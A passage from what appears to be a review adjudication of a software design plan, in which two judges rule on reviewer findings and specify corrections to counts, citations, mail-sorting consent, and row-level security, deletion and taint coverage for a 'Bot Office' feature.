  - There are eight `radar_*` tools (`tools/index.ts:77-84`, `:93-104`).
- Reasoning: The wording and counts are stale. D35's "`radar_*` agent tools" already covers the new tools by name, so they need no listing. D35 does miss non-tool readers: the Office's Radar desks (`load-office.ts:192`) and the smoke break's Radar briefing (`context.ts:125-127`).
- Fix to apply:
  1. **Wording.** At l.833, l.947 and l.3392, and in D35 l.126, replace "hardcoded competitor list (`src/server/radar/config.ts:36-108`)" / "hardcoded competitors" with "a seeded, table-owned competitor list (`config.ts:36`, `src/server/radar/competitors.ts`) with categories (`categories.ts`) and account marks (`marks.ts`)".
  2. **Counts.** At l.835 set "16 `Radar*` models" and "87 files". At l.836 set "eight agent tools (`agent/tools/index.ts:77-84`, `:93-104`), the four reads also in the Assistant thread".
  3. **D35 scope.** Append to its flag scope: "the Bot Office's Radar desks (`src/server/office/load-office.ts:192`), the smoke break's Radar briefing (`smoke-break/context.ts:125-127`) and the thread prompt's Radar line".
  4. The channel-id line moves are Judge B's line-drift cluster.


#### JA-8: Stale counts in 3.2, 3.7, 3.8, 3.10

Covers: from F-CORE-9

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness
- Plan location: l.445 ("Twenty-one procedures use it; the other ten"); l.687 ("Sixteen non-test files import the Composio client"); l.760 ("129 `*.test.ts` and 5 `*.test.tsx` … Radar has 41"); l.820 ("Twenty-one files call `after()`").
- What I checked:
  - **Assistant procedures.** `grep -rlE "= (assistantProcedure|protectedProcedure)" routers/assistant` gives 35 procedure files (31 at `646d5e3`, verified with `git grep`; plus `listSlackChannels` and the three sorting-consent procedures), 25 of them on `assistantProcedure`.
  - **Composio.** 19 non-test importers: the plan's 16 plus `sources/slack-channels.ts`, `office/smoke-break/send-email.ts` and `radar/crm-match.ts`.
  - **Tests.** 150 `*.test.ts`, 6 `*.test.tsx`. Radar has 49 under `src/server/radar` + `routers/radar` (44 at `39ec1b6`), or 55 counting every path containing "radar".
  - **`after()`.** 22 files.
- Reasoning: The reviewer's 34 procedures and 46 Radar tests do not reproduce. Corrected numbers are above.
- Fix to apply:
  - l.445: "Twenty-five of 35 procedures use it; the other ten…".
  - l.687: "Nineteen", naming the three extra files.
  - l.760: "150 `*.test.ts` and 6 `*.test.tsx` … Radar has 49 under `src/server/radar` and `routers/radar`".
  - l.820: "Twenty-two", adding `src/app/api/office/feed/route.ts`.
  - Leave l.3098 and l.13971 ("31 `assistant.*` procedures"), which describe what the `646d5e3` review examined.


#### JA-9: 6.8 says the plan is untracked; it is tracked on a branch

Covers: from F-SEC-6

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 6.8 l.3328; 6.12 l.3390-3396.
- What I checked: `git log -- docs/assistant-mode-plan.md` in the review worktree shows four commits (`19d33b6`..`198d046`) on `docs/assistant-mode-plan`. 6.12's "Internal documents" bullet already excludes the plan from publication, and its scan covers "every commit and every file".
- Reasoning: The "untracked" clause is false. The scrub concern is already handled by 6.12 and D35's squashed commit, so only the clause needs fixing.
- Fix to apply: l.3328: replace "the plan is untracked in the working tree today" with "the plan is tracked on the `docs/assistant-mode-plan` branch (PR #20), so the squashed public commit (6.12) must leave out `docs/assistant-mode-plan.md`".


#### JA-10: The processor table omits Apify and the AI Gateway and blurs the voice vendors

Covers: from F-SEC-7

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 6.1 Processors tier (l.3119); 6.6 table l.3247-3262 (voice row l.3259).
- What I checked: 6.1 names Apify, the Vercel AI Gateway, LiveKit, OpenAI Realtime and Smallest. The 6.6 table has no Apify or Gateway row and a "LiveKit and TTS vendor" row. `src/server/clients/apify.ts` and `smallest.ts` exist.
- Reasoning: The table is what the consent step and privacy page show, so it must match 6.1.
- Fix to apply: add rows "| Apify | LinkedIn pages and search results for Radar | owner | UNVERIFIED | existing (Radar users) |" and "| Vercel AI Gateway | image prompts | owner (`VERCEL_OIDC_TOKEN` or `AI_GATEWAY_API_KEY`) | UNVERIFIED | existing |". Rename l.3259's processor cell "LiveKit, OpenAI Realtime, Smallest".


#### JA-11: "Bubble wrap keeps working" without the worker is loose for M2 sends

Covers: from F-ARCH1-5

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low (downgraded from medium)
- Category: consistency
- Plan location: 5.1.3 l.1074 ("bubble wrap and all of M1 keep working"); D28 l.119 ("sends run only on the worker"); AC2.8 l.4714.
- What I checked: AC19 (l.3996), l.2049, AC21.7 (l.4864) and table K's worker row (l.6902) all say that in every mode a Send with a stale worker waits with "Sending is paused…" and expires after 10 minutes.
- Reasoning: The parenthetical conflicts with D28 and those ACs. The ACs are explicit and govern, so an implementer is unlikely to be misled. Low. F-P1B-7 raises the same point and is judged with p1b.
- Fix to apply: l.1074: replace "bubble wrap and all of M1 keep working" with "bubble wrap's drafting and all of M1 keep working; from M2 its in-app Send waits for the worker like every send (AC19)".


#### JA-12: 5.3.8's Radar row omits the two Vercel crons production uses

Covers: from F-ARCH1-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness
- Plan location: 5.3.8 l.1815; 3.10 l.816.
- What I checked: `vercel.json:11-18` has `/api/radar/scan` `0 14 * * *` and `/api/radar/roster` `0 13 * * 1`. 3.10 l.816 already lists all four crons. A grep for "only Vercel cron" or "one daily cron" finds nothing in the plan.
- Reasoning: The row is incomplete. The reviewer's claim that 5.1.3 and 5.3.8 call the sweep the only cron is not in the text and is rejected. The `config.ts:268` → `:329` move belongs to Judge B's line-drift cluster.
- Fix to apply: l.1815 "Triggered by" cell: "the Vercel crons `/api/radar/scan` (`0 14 * * *`) and `/api/radar/roster` (`0 13 * * 1`) (`vercel.json:11-18`, 3.10), plus a QStash tick every 10 minutes where QStash is configured". Its notes cell follows JA-4 item 6.

**Findings in Judge A's reviewer files that belong to Judge B's clusters:**
- F-CORE-2: MERGED into Judge B brief triage / sorting consent.
- F-CORE-4: MERGED into Judge B `CronJob.kind` third value.
- F-CORE-10: MERGED into Judge B line drift.
- F-SEC-2 (sorting-consent half): MERGED into Judge B brief triage / sorting consent. The smoke-break half is in JA-2.
- F-SEC-3: MERGED into Judge B Bot Office surfacing / RLS / deletion.
- F-ARCH1-3: MERGED into Judge B brief triage / sorting consent.
- F-ARCH1-4: MERGED into Judge B `CronJob.kind` third value. Its 5.3.8 "Smoke break" job-table row is Judge B's to apply.
- F-ARCH1-6: MERGED into Judge B Bot Office surfacing / RLS / deletion.
- F-ARCH1-7: MERGED into Judge B line drift.


### Judge B: memory, Phase 1, brief triage, line drift, the Bot Office and `CronJob.kind`


#### JB-1: Brief mail sorting and its per-model consent (`564abb8`) are unknown to the plan

Covers: from F-P1B-1; merged: F-CORE-2, F-ARCH1-3, F-P1A-3, F-P1A-4, F-P1C-3, F-SEC-2 (sorting part), F-DATA-2, F-P2E-11, F-REL-10, F-P2A-5 (a)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): high
- Category: partly-shipped / contradicted / consistency
- Plan location: D14 l.105; D38 l.129; 3.2 l.448-452; 5.1.1 l.1033; 5.1.4 l.1102; 5.3 brief row l.1901; 6.6 l.3239; 7.5 l.3538; 8.x l.4100-4111, 4120, 4318; 9.4 item 9 l.4515; 10.1 item 2 l.4566; 10.4 l.4637; AC2.3 l.4709; US-7 l.4749, AC7.3 l.4752, AC7.9 l.4758, AC7.10 l.4759; WP4 l.5178, 5188, 5210; WP10 l.5520-5560; 10.8 l.6052, 6686-6689; 10.11 l.7004; 11.4 inbox triage l.8229; AC39.6 l.8419; 11.9 l.10779, 10808; 14.2a l.13888-13902.
- What I checked: `src/server/assistant/brief/get-brief.ts:31` (`MAIL_SAMPLE = 25`), `:38-80` (`mailSorter`: `getSortingConsent`, `resolveAgentModel(instanceId, anthropicModel)`, `generateText` with `maxOutputTokens: 1000`, `maxRetries: 0` at `:67`), `:150-163` (query `in:inbox newer_than:7d -category:promotions -category:social`), `:216-240` (`selectBriefMail` then `sortBriefMail`, 20 s per call, 40 s total); `mail-candidates.ts:7-11` (drops only SPAM/TRASH/SENT/DRAFT, self-mail, duplicates; list, CC-only and automated mail kept on purpose); at `39ec1b6` the same file still dropped `CATEGORY_PROMOTIONS`/`SOCIAL` and `max_results` was 10 (`git show 39ec1b6:…get-brief.ts:94`); `triage.ts:64-108` (four rules `bulk`, `category`, `auto-reply`, `calendar-response`, all `can_wait`), `:119-167` (prompt: From/To/Cc/Date/Subject/Auto-Submitted plus the snippet, ≤300 chars after `mail-candidates.ts:59`, framed as data), `:207-218`; `sort-mail.ts:45-96` (8 in parallel; no sorter → `not_sorted`; a failure → `needs_you` "Could not be sorted"); `sorting-consent.ts:31-94` (per model id, refuses a changed model); `prisma/schema.prisma:196-197` (prep) and `:208-209` (sorting), migration `20261027150000_assistant_sorting_consent`; `routers/assistant/brief/index.ts:8-14` (three `assistantProcedure`s); `_components/inbox-sorting-card.tsx` (rendered `assistant-page-client.tsx:95`); `thread/tools.ts:37` (`assistant_brief` returns verdicts) and `schedule.ts:22-23` (job prompt "mail the brief marks needs_you with its reason"); `evals/triage/README.md` (62 synthetic messages, rules settle 12, "must never settle one that needs her", rules part in `pnpm test` via `triage.test.ts`); `assistant/README.md:38-44`. `getBrief` is fetched only on demand (`assistant-page-client.tsx:26-35`, `enabled: false`). `grep` of the plan for `SortingConsent`, `sort-mail`, `triage.ts`, `564abb8` returns nothing.
- Reasoning: Present-tense claims about main are false ("makes no model call", "deterministic reader", "at most 10", "`selectBriefMail` drops … lists, CC-only mail and automation"), D14's single-consent migration leaves a second consent pair behind, and WP10 would build a second sorter with the opposite policy (hard-exclude noreply/list/CC mail, which main keeps because a failed payment or a team security@ report needs the user, as its eval set encodes). D40 makes main the baseline, so the plan builds on `triage.ts`; no owner decision is needed. Sub-claim rejected: AC7.3's "no model call" stays correct, because its precondition is no new mail, and the sort makes no call without candidates. Main already uses the model the user chose (`resolveAgentModel` on `anthropicModel`), so the only D14 gap is the consent object.
- Fix to apply:
  1. **D14 (l.105).** Decision column: replace "Consent follows main's meeting-prep semantics (`assistantPrepConsentAt` and `assistantPrepConsentModel`, `src/server/assistant/prep/consent.ts`)" with "Consent follows main's per-model semantics (meeting prep: `assistantPrepConsentAt`/`Model`, `prep/consent.ts`; inbox sorting: `assistantSortingConsentAt`/`Model`, `brief/sorting-consent.ts`, `564abb8`)", and after "that the thread, the brief and Sources require" insert "(the brief's inbox sorting included, through `resolveProcessor(instanceId, "triage")`); both column pairs fold into it". Rationale column: replace "Today the thread, the brief and Sources send mail and calendar content to the model provider and HydraDB with no consent step." with "Today meeting prep and, since `564abb8`, the brief's inbox sorting each ask a per-model consent; the thread, the scheduled brief's own turn and Sources still send mail and calendar content to the model provider and HydraDB with no consent step."
  2. **D38 (l.129).** Replace "a deterministic "needs a reply" prefilter (direct recipient, a question, no reply in the thread, age), built on `selectBriefMail` and tested against newsletters" with "main's mail sorting (`564abb8`): `selectBriefMail` keeps every inbound message (`mail-candidates.ts:7-11`), `triage.ts` rules settle bulk, Promotions/Social, auto-replies and invitation answers as can wait with no model call, and the user's model sorts the rest into needs you / can wait with a reason under the provider consent (a message it cannot sort is shown under needs you); the plan adds three can-wait rules (`replied`, `stale`, `suppressed`) and keeps `evals/triage` green". Replace ""why is this here" and "not useful" on every item" with ""why is this here" (the item's `reason` and `decidedBy`) and "not useful" on every item". After "no model call on an empty day" add "(empty: no candidates, events, follow-ups or drafts; the sort makes no call then)".
  3. **10.1 item 2 (l.4566).** Replace "mail that passes the deterministic "needs a reply" prefilter" with "mail sorted into needs you / can wait with a one-line reason (main's triage, `564abb8`: rules first, then the user's model under the provider consent)".
  4. **AC7.9 (l.4758).** Replace with: "**AC7.9** Given fixture mail with a Promotions newsletter carrying `List-Unsubscribe`, an out-of-office (`Auto-Submitted: auto-replied`), an invitation answer ("Accepted: …"), a message I already replied to in its thread, a direct question older than 7 days and a direct question from yesterday, When the brief's mail is sorted with a stub model that answers `needs_you`, Then the first five are `can_wait` with `decidedBy` `rule:bulk`, `rule:auto-reply`, `rule:calendar-response`, `rule:replied` and `rule:stale` and no model call is made for them, and only yesterday's question is sent to the model and listed under Needs you. Given no provider consent for my current model, Then that question is `not_sorted` and nothing goes to a model. `brief/triage.test.ts` and `evals/triage/run.ts --rules-only` stay green (no rule settles a message labelled needs_you)." In AC7.1 rename the section "Needs a reply" to "Needs you"; in AC7.10 the mail example becomes "the reason and who decided it (a rule or the model)". Head US-7 (l.4749) "(WP10; partly shipped: the job, the thread run, delivery and mail sorting with its consent, `564abb8`)".
  5. **WP10 (l.5520-5560).** Status (l.5522): replace "The deterministic on-demand reader `getAssistantBrief` (`get-brief.ts:26`) reads at most 10 inbox messages … drops self-mail, lists, CC-only mail and automation." with "The on-demand reader `getAssistantBrief` (`get-brief.ts:82`) reads at most 25 inbox messages of the last 7 days outside Promotions and Social in metadata format (`:31`, `:150-163`) and at most 25 of today's events; `selectBriefMail` (`mail-candidates.ts:13`) drops only sent, draft, spam, trash, self-mail and duplicates. Since `564abb8` every candidate is sorted needs you / can wait with a reason and `decidedBy`: rules (`triage.ts:64-108`), then the user's model (`sort-mail.ts`, 8 in parallel, 20 s per call, 40 s total, `maxRetries: 0`) only while `assistant.brief.*SortingConsent` covers the selected model, otherwise `not_sorted`; the `assistant_brief` tool, and so the daily brief, returns the same verdicts (`schedule.ts:23`); `evals/triage` measures it." Purpose (l.5524): "a deterministic "needs a reply" prefilter" → "main's needs-you sorting with three added can-wait rules". Files to add: delete the `needs-reply.ts` bullet (l.5528) and add under Files to modify: "`brief/triage.ts`: three more `RULES`, all `can_wait`: `replied` (a later message from one of the user's own addresses in the thread, read with `GMAIL_FETCH_MESSAGE_BY_THREAD_ID`, WP1(h), only for messages the shipped rules leave), `stale` (older than 7 days at the brief's start), `suppressed` (sender has an `assistant_brief_feedback` row); no rule may settle a message as needs_you; `evals/triage` gains fixtures for the three. `get-brief.ts:38-80`: the sorter comes from `resolveProcessor(instanceId, "triage")` and `consentCovers(consent, model, "brief")` (WP4) instead of `getSortingConsent`." `build-brief-context.ts`: replace "deterministic, no LLM, built on `getAssistantBrief`" with "no model call of its own; the mail section is `getAssistantBrief`'s sorted mail, whose per-message calls happen only for candidates and only under the provider consent; `empty` is decided before sorting", and in its Mail bullet "then `selectNeedsReply`" → "then sorted". `itemFeedback`: "`selectNeedsReply` suppresses those senders" → "the `suppressed` rule settles those senders as can wait". Drop the plan's 2-hour lower age bound (a rule that defers fresh mail would put urgent mail under can wait, against `triage.ts`'s invariant). Size line: "1 for the prefilter" → "1 for the three rules, the item feedback and the promised window" (M (3) stands).
  6. **10.8 (l.6052, l.6686-6689).** l.6052: replace "`ComposioClawInstance.assistantPrepConsentAt` and `assistantPrepConsentModel` (`:195-196`) are read until WP4 moves prep to `providerConsent`, and dropped in migration 3." with "`ComposioClawInstance.assistantPrepConsentAt`/`assistantPrepConsentModel` (`:196-197`) and `assistantSortingConsentAt`/`assistantSortingConsentModel` (`:208-209`, migration `20261027150000_assistant_sorting_consent`, `564abb8`) are read until WP4 moves prep and inbox sorting to `providerConsent`, and dropped in migration 3." Migration 3's diff gains `- assistantSortingConsentAt DateTime? // replaced by AssistantSettings.providerConsent (WP4)` and `- assistantSortingConsentModel String?`.
  7. Same change elsewhere: WP4 status (l.5178) "meeting-prep consent is two instance columns bound to a model id" → "meeting-prep and inbox-sorting consents are two column pairs bound to a model id (`:196-197`, `:208-209`; `prep/consent.ts`, `brief/sorting-consent.ts`)"; WP4 Files to modify (after l.5188) add "`brief/sorting-consent.ts`, `get-brief.ts:38-80` and `assistant.brief.{get,grant,revoke}SortingConsent`: sorting requires the current `providerConsent` (purpose `brief`); the procedures and `inbox-sorting-card.tsx` retire into the wizard's step 4; migration 3 drops both pairs"; WP2's owner backfill (l.1044) copies an active sorting consent as it does prep's. 8.x: add a row for `20261027150000_assistant_sorting_consent` after l.4107 ("Folded into `providerConsent` (D14)"), and add the two columns to l.4120 and l.4318. 3.2 (l.450): "It makes no model call and persists nothing." → "It persists nothing; since `564abb8` it sorts mail with the user's model after a per-model consent (`brief/sorting-consent.ts`)", l.452 per item 5, l.448 adds the inbox-sorting card. 5.1.1 (l.1033) and 6.6 (l.3239): the same "Today …" sentence as item 1. 5.1.4 (l.1102): the wizard also absorbs the inbox-sorting card. 5.3 brief row (l.1901): as item 2. 7.5 (l.3538): "except the Radar judge and the Assistant's meeting prep, which set 0" → "except the Radar judge, meeting prep and the brief's mail sorting (`get-brief.ts:67`), which set 0". 9.4 item 9 (l.4515): "the thread, the brief (its inbox sorting included) and Sources require the provider consent". 10.4 (l.4637): "replaces the meeting-prep and inbox-sorting consents". AC2.3 (l.4709): "…and meeting prep and inbox sorting use it instead of their own consents". 10.11 (l.7004): replace `needs-reply.test.ts (…)` with "extend `brief/triage.test.ts` (the three rules; no rule settles a needs_you fixture), `brief/get-brief.test.ts` (sorter from `consentCovers`)". 11.4 (l.8229): "The candidate filter reuses `selectBriefMail`'s rules for self-mail, lists, CC-only mail and automation (`mail-candidates.ts:16`)" → "The candidate filter is `selectBriefMail` (`mail-candidates.ts:13`, which keeps list, CC-only and automated mail since `564abb8`), and classification extends `triage.ts`'s rules and prompt with the label". AC39.6 (l.8419) and 11.9 (l.10808): "extends `evals/triage` (62 messages, `564abb8`) with the label; label accuracy ≥ 85% (proposed) and needs-you recall no lower than the shipped prompt's"; 11.9 (l.10779): evals live in `evals/<name>/` at the repo root, as `evals/triage`. 14.2a: add row "Q4 | The brief's inbox sorting asks a per-model consent (`564abb8`), the second after meeting prep | Nothing new: both fold into `providerConsent` (D14)". 9.3: add a row for `564abb8`.
  8. Spend: `assistant.getBrief` and the `assistant_brief` tool now make up to 25 model calls of up to 1,000 output tokens each on the user's model, house slots included. Add `assistant.getBrief` to WP0 0.6's limiter table (key `brief:<userId>`, 20 per day, as `radar_draft`), and count the sort's calls in the run budget of the thread or brief run that calls the tool.


#### JB-2: Citations drifted after `39ec1b6`

Covers: from F-ARCH2-7; merged: F-ARCH1-7, F-CORE-10, F-P1A-7, F-P1B-8, F-P1C-7, F-P2C-9, F-P3B-11, F-P2A-6, F-P2B-16, F-P3A-13, F-DATA-10, F-P2E-12, F-REL-13

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: preamble l.7 ("Every claim about the code cites `path:line` at `646d5e3`, or at `7fc9d44`, `eee1634` or `39ec1b6` …"); 14.4 l.13919-13923; citations throughout.
- What I checked: `git log 646d5e3..bb9c90c` per cited file and `git diff --unified=0 646d5e3 bb9c90c` hunks for `setup.ts`, `system-prompt.ts`, `tools/index.ts`, `run-single-job.ts`, `schema.prisma`, `README.md`, `radar/config.ts`, `root.ts`, `hydra-sync.ts`, `publish.ts`, `runs.ts`; old vs new text at each line listed below (`git show 646d5e3:<file>` and `sed -n` at `bb9c90c`).
- Reasoning: The preamble already pins citations to `646d5e3`, so drift alone is a 14.4 note. Four groups are corrected individually because the old line now holds different code that a reader would take for the cited thing, or because they are edit points or instructions. Rejected sub-points (not drift since the base): `whatsapp-link.ts`, `run-segments.ts`, `ci.yml`, `shareAccountToSlack.ts`, `shareBrief.ts` have no commit after `646d5e3`, so any mismatch was there at the base (F-P3A-13, F-ARCH1-7, F-P1C-7, F-P1A-7); `src/workers/agent/index.ts`, `activity-memory.ts`, `env.ts`, `sync-due.ts` changed only in `7fc9d44`, which 14.4 already maps (`sync-due.ts:57` + 17 = `:74`, the `hydraCollectionFor` call, so F-P1B-8's "error log" sub-point is wrong); the 10.10 cite of `src/server/outbox/lease.ts` (l.6967) is the target design table, not a claim about main (F-P1C-7 sub-point).
- Fix to apply:
  1. Explicit corrections (old → new, `main` at `bb9c90c`):
     - `src/server/assistant/brief/get-brief.ts` (restructured by `564abb8`; `:58-63` now holds the sorter's `resolveAgentModel`/`generateText`): `:20-23` → `:24-29` (l.451, 2667, 12180, 12479); `:26` → `:82` (l.450, 4550, 5522, 7978); `:51` → `:114` (l.5751, 5814); `:58-63` → `:121-126` (l.11680, 11708, 11794, and the WP Files-to-modify entry at l.12023); `:87-140` → `:150-215` (l.452); `:147` → `:216-220`, with `selectBriefMail` defined at `brief/mail-candidates.ts:13` (l.1901); `:174-190` → `:278-294` (l.452).
     - `src/server/assistant/thread/prompt.ts:22-23` (Radar and commitments rules) → `:25-26`, and `:23` (commitments rule) → `:26` (l.122, 674, 899, 1031, 1917, 2092, 2430, 3133, and WP5's move instruction at l.5295); at `bb9c90c` `:22` is the "### Rules" heading and `:23` the untrusted-data rule. `prompt.ts:1-25` → `:1-28` (l.490).
     - `src/server/cron/run-single-job.ts:240-246` (the brief branch, where the gate check goes) → `:250-256` (l.447, 862, 4507, 5183 WP4 edit point, 14003, 14007); `:241-247` → `:251-257` (l.1954); `:238-258` → `:248-268` (l.5522, 7976, 11838, 12050); `:238-319` → `:248-329` (l.4550, 1127, and WP10's edit point l.5553). At `bb9c90c` `:236-242` is the smoke-break branch, which skips `prepareAgentRun`.
     - Migration anchors: "after `20261022020000_radar_hydra_sync`" (l.4113, 6045, 7737, 8263, 8709, 9725, 12575) and "after `20261022030000_mcp_server_headers`" (l.131 D40, l.5128 WP2, l.13923) → "after the newest migration on `main` (`20261028130000_office_smoke_break_notes` at `bb9c90c`)". The migrations table of 8.2 (l.4100-4111) gains the nine migrations from `20261022030000_mcp_server_headers` to `20261028130000_office_smoke_break_notes` (roles: sorting consent, JB-1; `office_feed`, `office_smoke_break`, JB-3; Radar competitors, categories, roster budget, account marks: team tables).
  2. Add one bullet to 14.4 after l.13922: "Citations into files changed after `39ec1b6` are at `646d5e3` unless corrected. At `bb9c90c`: `agent/setup.ts` adds 1 to lines 22-587 and 3 from 588; `agent/system-prompt.ts` adds 3 from 212; `agent/tools/index.ts` `createCustomTools` `:31-78` is `:36-88` (memory and knowledge tools `:46-62` are `:55-71`, Radar tools `:67-75` are `:76-89`); `src/server/cron/run-single-job.ts` adds 2 to lines 24-233 and 10 to 234-358, rewrites 359-378 (`requestCronContinuation`), adds 7 to 379-411 and 41 from 412 (`settleFailure` `:491`, `finalizeFailure` `:571`); `prisma/schema.prisma` adds 1 to lines 46-197, rewrites the instance columns at 198-212, adds 14 to 213-284, 17 to 285-739 (every Assistant, `Conversation`, `Message` and `CronJob` model), 18-27 through the Radar settings and competitor models, 60 to 799-967, 70-71 to 968-1064 and 72 from 1065 (`radar_action` `:1294-1332`), and `office_feed`/`office_smoke_break` are new at `:1382-1437`; `src/server/assistant/README.md` adds 4 to lines 43-108 and 5 from 109; `src/server/radar/config.ts` adds 49 from 110, 54 from 174, 58 from 206 and 61 from 217 (Radar tick `:329`, Kimi prices `:864-867`); `src/server/api/root.ts` adds 1 from 7 and 2 from 14; Radar's `hydra-sync.ts`, `hydra-documents.ts`, `publish.ts` and `runs.ts` moved by up to 28 lines (find by symbol)."


#### JB-3: The Bot Office: the plan does not use it as the surfacing layer, and its tables, writers and ingress are missing from RLS, deletion, the tombstone, HydraDB targets and taint

Covers: from F-P1C-4; merged: F-P1B-5, F-DATA-1, F-P2E-5, F-SEC-3, F-P1B-3, F-P2D-4, F-ARCH2-2 (document rows), F-CORE-5, F-P2A-5 (b, d), F-ARCH1-6, F-P1B-4, F-P2B-3, F-P3B-3 (cabinet part)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): high (data plane, items 1-5); medium (surfacing, item 6)
- Category: contradicted / security / reliability / consistency
- Plan location: Bot Office appears only at l.22 and l.709 (`grep -i "bot office\|office_status\|dashboard/office"`); D6 l.97; 3.6 l.626; 5.3.14 l.1967; 5.4.7 hit table l.2394-2401; 6.4 l.3167ff; 6.7 l.3297-3300; 8.2.3; WP11 l.5582; WP12 l.5622; WP14 l.5690ff; WP17 l.5814-5818; WP25 l.6026-6035; 10.8 migration 2 l.6524-6563; 11.4.8 l.8247; 11.6.5 l.9218-9228; WP37 l.7333; WP53 l.9631; WP75 l.12047-12050.
- What I checked: `prisma/schema.prisma:1382-1403` (`OfficeFeed`, `userId @unique`, `tokenHash @unique`, `snapshot Json`, cascade on `User`) and `:1410-1435` (`OfficeSmokeBreak`, `instanceId`, `transcript`/`ideas`/`notes Json`, cascade on the instance); `deleteInstance.ts:17-47` (deletes messages, jobs, legacy memory and the instance; never the `User`, so `office_feed` survives); `src/app/api/office/feed/route.ts:12-55` (no limiter: only `chat/route.ts` calls `slidingWindowAllow`; `after(mirrorOfficeBots)` at `:31-45`, skipped when no instance exists) and `:58-65` (GET looks the feed up by `tokenHash`, no session); `ingest-feed.ts:55-58` (same lookup); `feed-payload.ts:16-20` (1 MB, 200 bots, 600-char texts); `feed-token.ts:3-18`; `hydra-mirror.ts:28-34`, `:40-78` (`office_<sha>`, type `office_bot`, text from `currentTask`, `waitingOn`, `recentActivity`), `:60-61` (`office_line_*`, `office_activity`/`office_waiting`), `:86-117` (into `hydraCollectionFor(instanceId)`); `smoke-break/run.ts:482-497` (`void hydraIngestAppKnowledge`, `smoke_<breakId>`, `office_smoke_break`) and `context.ts:118-127` (reads the user's collection and `hydraRadarCollection()`); `load-office.ts:65-108` (reads `conversation`, every `cronJob` kind, `assistantSource`, and for Radar users `radarScan`/`radarAction`), `:131-157`; `app-bots.ts:112-118` (`isChatDesk` keeps `kind === "chat"`), `:201` ("Daily brief"), `:206-270` (`cronBot` status from `CronRun`, label from `nextRunAt`); `grep` of non-test `~/server/clients/db` importers: 146 at `646d5e3` (the plan's number was right), 169 at `bb9c90c`, 12 of them Office files. Plan: migration 2's tenant list (l.6531-6538), user-keyed group (l.6543-6551) and system-only list (l.6554-6556) name neither table; WP14 grants "from an explicit list of tenant tables" and `rls-check --ci` checks only tables "with an `instanceId` column"; WP11's writer list (l.5582) and 6.7's (l.3300) omit both writers; 5.4.7's table has no row for `office_*`, `office_line_*` or `smoke_*` and no catch-all.
- Reasoning: After the RLS cutover `trustclaw_app` has no grant on either Office table, so `getOffice`, `office_status` and the smoke break fail with "permission denied", and `load-office.ts` also reads `radar_*`, which the plan makes system-only; `office_feed` would pass `rls-check --ci` because it has no `instanceId`. Deleting the instance leaves a live feed token and its third-party snapshot. Two fire-and-forget writers bypass the tombstone and the per-instance target, the class of Appendix B finding 29. Third-party pushed text reaches `hydra_search` untainted, the class of finding 22. Nothing here leaks across tenants today (the mirror writes only to the user's own collection, `route.ts:33-44`), so this is high, not critical. On surfacing, main already answers "what are you working on" and "what waits on you" (`office_status`, the Office inbox), and the plan's Phase 2 tasks and WP75 migration would leave that floor wrong. F-P2B-3 and F-P3B-3 show the concrete breakage: `kind="task"` threads are not chat desks, and migrated routines stop writing `CronRun`.
- Fix to apply:
  1. **RLS** (10.8 migration 2, WP14, 8.2.3, 11.7.6): add `office_smoke_break` to the `"instanceId"` tenant list and `office_feed` to the user-keyed group beside `composio_claw_instance` (`USING ("userId" = app_user_id())`); add both to `scripts/db-roles.ts`'s grant list; change the `rls-check --ci` rule (WP14 CI bullet, AC18.8) to "every table with an `instanceId` or `userId` column". WP14's system-client allow-list gains `src/app/api/office/feed/route.ts` and `src/server/office/ingest-feed.ts` (lookup by `tokenHash`); `load-office.ts:93-105` reads Radar rows through a `src/server/radar/` helper on the system client. WP14 status: "146" → "169 at `bb9c90c` (146 at `646d5e3`), 12 under `src/server/office`, `routers/office` and `api/office`".
  2. **Deletion** (6.7, WP11): 6.7 "Today" (l.3297) adds "the `office_feed` row (keyed by the user: its pushed snapshot and a feed token that still authenticates)"; WP11's instance deletion and "Delete Assistant data" delete `office_feed` (revoking the token), and Phase 2's `AccountDeletion` lists it with the `User` cascade. `office_smoke_break` already cascades with the instance.
  3. **HydraDB writers** (WP11 l.5582, 6.7 l.3300, WP17 l.5814-5818, 11.6.5 l.9218-9228, WP51-WP53): add `src/server/office/hydra-mirror.ts` (`mirrorOfficeBots`, run in `after()` by `api/office/feed/route.ts:31-45`) and `src/server/office/smoke-break/run.ts:482-497` to "every HydraDB writer resolves its target through `hydraTargetFor(instanceId, { forWrite: true })`"; `smoke-break/context.ts:118-127` reads the user's collection through `hydraTargetFor` and Radar's through the deployment target. 11.6.5 gains the row "Bot Office documents (`office_*`, `office_line_*`, `smoke_*`) | HydraDB only | copied by id like `act_*`"; WP53's tombstone entry points add `/api/office/feed` and the smoke-break job.
  4. **Taint** (D6 l.97, 5.4.7 l.2394-2401, 9.4 item 6, 3.6 l.626): 5.4.7 gains rows "`office_*`, `office_line_*` (`office_bot`, `office_activity`, `office_waiting`) | always tainted, source `office_feed` (text pushed by an outside platform) | dropped | labelled; taints the run", "`smoke_*` (`office_smoke_break`) | tainted (model text over memory, Sources and Radar) | dropped | labelled; taints the run" and "any other id | dropped | dropped | dropped"; D6's taint sources and 9.4 item 6 add `office_feed`; 3.6 says the collection now holds these three document kinds as well. (Tool-level taint for `office_status` and `smoke_break_ideas` is Judge A's thread tool-set verdict.)
  5. **Credentials and abuse** (6.4, WP0 0.6): 6.4's inventory adds "`office_` feed tokens: sha256 in `OfficeFeed.tokenHash` (`feed-token.ts`); blast radius: arbitrary bot status into one user's floor and HydraDB collection; rotate in Office → Feed"; WP0 0.6 adds a per-token sliding window on `POST /api/office/feed` (each push is up to 1 MB and a HydraDB write on the deployment key).
